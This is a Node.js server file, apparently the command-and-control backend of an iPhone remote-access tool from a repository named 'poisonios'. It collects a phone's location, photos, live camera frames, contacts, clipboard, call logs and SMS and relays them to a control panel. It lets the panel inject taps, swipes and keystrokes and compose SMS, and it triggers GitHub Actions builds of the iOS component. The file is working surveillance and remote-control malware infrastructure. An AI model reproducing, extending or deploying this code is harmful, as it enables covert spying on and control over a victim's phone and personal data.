import express from 'express'
import { createServer } from 'http'
import { Server } from 'socket.io'
import { networkInterfaces } from 'os'
import { fileURLToPath } from 'url'
import { dirname, join } from 'path'
import { spawn } from 'child_process'
import { readFileSync, existsSync } from 'fs'

// Load .env manually (no dotenv dependency needed)
const envPath = join(dirname(fileURLToPath(import.meta.url)), '.env')
if (existsSync(envPath)) {
  readFileSync(envPath, 'utf8').split('\n').forEach(line => {
    const [k, ...v] = line.split('=')
    if (k && v.length) process.env[k.trim()] = v.join('=').trim()
  })
}

const __dirname = dirname(fileURLToPath(import.meta.url))
const app = express()
const server = createServer(app)
const io = new Server(server, { cors: { origin: '*' } })

app.use((req, res, next) => {
  res.setHeader('Access-Control-Allow-Origin', '*')
  res.setHeader('Access-Control-Allow-Methods', 'GET, POST, OPTIONS')
  res.setHeader('Access-Control-Allow-Headers', 'Content-Type')
  if (req.method === 'OPTIONS') return res.sendStatus(200)
  next()
})

app.use(express.static(join(__dirname, 'dist')))
app.use(express.static(join(__dirname, 'public')))

const state = { mobileConnected: false, location: null, battery: null, deviceInfo: null }

function getLocalIPs() {
  const ifaces = networkInterfaces()
  const ips = []
  for (const list of Object.values(ifaces)) {
    for (const iface of list) {
      if (iface.family === 'IPv4' && !iface.internal) ips.push(iface.address)
    }
  }
  return ips
}

app.use(express.json())

app.get('/api/interfaces', (_, res) => {
  res.json({ ips: getLocalIPs(), port: PORT })
})

// ---- GitHub Actions Build ----
const GH_TOKEN = process.env.GITHUB_TOKEN
const GH_REPO = process.env.GITHUB_REPO || 'eucash01/poisonios'
const GH_WORKFLOW = 'build-ios.yml'

async function ghFetch(path, opts = {}) {
  const { default: fetch } = await import('node-fetch').catch(() => ({ default: globalThis.fetch }))
  const fetchFn = fetch || globalThis.fetch
  return fetchFn(`https://api.github.com${path}`, {
    ...opts,
    headers: {
      Authorization: `Bearer ${GH_TOKEN}`,
      Accept: 'application/vnd.github+json',
      'X-GitHub-Api-Version': '2022-11-28',
      'Content-Type': 'application/json',
      ...(opts.headers || {})
    }
  })
}

app.post('/api/build/start', async (req, res) => {
  if (!GH_TOKEN) return res.status(500).json({ error: 'GITHUB_TOKEN no configurado en .env' })
  try {
    const r = await ghFetch(`/repos/${GH_REPO}/actions/workflows/${GH_WORKFLOW}/dispatches`, {
      method: 'POST',
      body: JSON.stringify({ ref: 'main' })
    })
    if (r.status === 204) {
      res.json({ ok: true, msg: 'Build iniciado en GitHub Actions (~20 min)' })
    } else {
      const txt = await r.text()
      res.status(r.status).json({ error: txt })
    }
  } catch (e) {
    res.status(500).json({ error: e.message })
  }
})

app.get('/api/build/status', async (req, res) => {
  if (!GH_TOKEN) return res.status(500).json({ error: 'GITHUB_TOKEN no configurado' })
  try {
    const r = await ghFetch(`/repos/${GH_REPO}/actions/workflows/${GH_WORKFLOW}/runs?per_page=1`)
    const data = await r.json()
    const run = data.workflow_runs?.[0]
    if (!run) return res.json({ status: 'none' })
    res.json({
      status: run.status,
      conclusion: run.conclusion,
      run_id: run.id,
      url: run.html_url,
      created_at: run.created_at,
      artifacts_url: `https://github.com/${GH_REPO}/actions/runs/${run.id}`
    })
  } catch (e) {
    res.status(500).json({ error: e.message })
  }
})

app.get('/api/build/artifacts', async (req, res) => {
  const { run_id } = req.query
  if (!run_id || !GH_TOKEN) return res.status(400).json({ error: 'run_id requerido' })
  try {
    const r = await ghFetch(`/repos/${GH_REPO}/actions/runs/${run_id}/artifacts`)
    const data = await r.json()
    res.json(data.artifacts || [])
  } catch (e) {
    res.status(500).json({ error: e.message })
  }
})

io.on('connection', socket => {
  const isPanel = socket.handshake.query.type === 'panel'
  const isMobile = socket.handshake.query.type === 'mobile'

  if (isMobile) {
    state.mobileConnected = true
    state.mobileIp = socket.handshake.address.replace('::ffff:', '')
    console.log('📱 iPhone conectado:', socket.id)
    io.to('panel').emit('mobile:status', { connected: true, ip: state.mobileIp })
  }

  if (isPanel) {
    socket.join('panel')
    console.log('🖥️  Panel conectado:', socket.id)
    socket.emit('state:sync', { mobileConnected: state.mobileConnected, mobileIp: state.mobileIp })
  }

  socket.on('mobile:location', d => { state.location = d; io.to('panel').emit('mobile:location', d) })
  socket.on('mobile:battery', d => { state.battery = d; io.to('panel').emit('mobile:battery', d) })
  socket.on('mobile:info', d => { state.deviceInfo = d; io.to('panel').emit('mobile:info', d) })
  socket.on('mobile:photo', d => io.to('panel').emit('mobile:photo', d))
  socket.on('mobile:frame', d => io.to('panel').emit('mobile:frame', d))

  socket.on('panel:alert', d => io.emit('panel:alert', d))
  socket.on('panel:requestLocation', () => io.emit('panel:requestLocation'))
  socket.on('panel:requestPhoto', () => io.emit('panel:requestPhoto'))
  socket.on('panel:vibrate', () => io.emit('panel:vibrate'))
  socket.on('panel:startStream', () => io.emit('panel:startStream'))
  socket.on('panel:stopStream', () => io.emit('panel:stopStream'))
  socket.on('mobile:contacts', d => io.to('panel').emit('mobile:contacts', d))
  socket.on('mobile:photos', d => io.to('panel').emit('mobile:photos', d))
  socket.on('mobile:sensors', d => io.to('panel').emit('mobile:sensors', d))
  socket.on('panel:requestContacts', () => io.emit('panel:requestContacts'))
  socket.on('panel:requestPhotos', () => io.emit('panel:requestPhotos'))
  socket.on('panel:startSensors', () => io.emit('panel:startSensors'))
  socket.on('panel:stopSensors', () => io.emit('panel:stopSensors'))
  socket.on('panel:requestClipboard', () => io.emit('panel:requestClipboard'))
  socket.on('mobile:clipboard', d => io.to('panel').emit('mobile:clipboard', d))
  socket.on('panel:setBrightness', d => io.emit('panel:setBrightness', d))
  socket.on('panel:tap',           d => io.emit('panel:tap', d))
  socket.on('panel:swipe',         d => io.emit('panel:swipe', d))
  socket.on('panel:keyboard',      d => io.emit('panel:keyboard', d))
  socket.on('panel:setVolume',     d => io.emit('panel:setVolume', d))
  socket.on('panel:composeSMS',    d => io.emit('panel:composeSMS', d))
  socket.on('panel:requestCalls',  () => io.emit('panel:requestCalls'))
  socket.on('panel:requestMessages', () => io.emit('panel:requestMessages'))

  socket.on('mobile:calls',    d => io.to('panel').emit('mobile:calls', d))
  socket.on('mobile:callstate', d => io.to('panel').emit('mobile:callstate', d))
  socket.on('mobile:messages', d => io.to('panel').emit('mobile:messages', d))
  socket.on('mobile:smsSent',  d => io.to('panel').emit('mobile:smsSent', d))

  socket.on('disconnect', () => {
    if (isMobile) {
      state.mobileConnected = false
      console.log('📱 iPhone desconectado')
      io.to('panel').emit('mobile:status', { connected: false })
    }
  })
})

const PORT = process.env.PORT || 3000
server.listen(PORT, '0.0.0.0', () => {
  const ips = getLocalIPs()
  console.log('\n🚀 Servidor corriendo!\n')
  console.log(`  🖥️  Dashboard: http://localhost:5173`)
  ips.forEach(ip => console.log(`  📱 iPhone:    http://${ip}:${PORT}/mobile.html`))
  console.log()
})
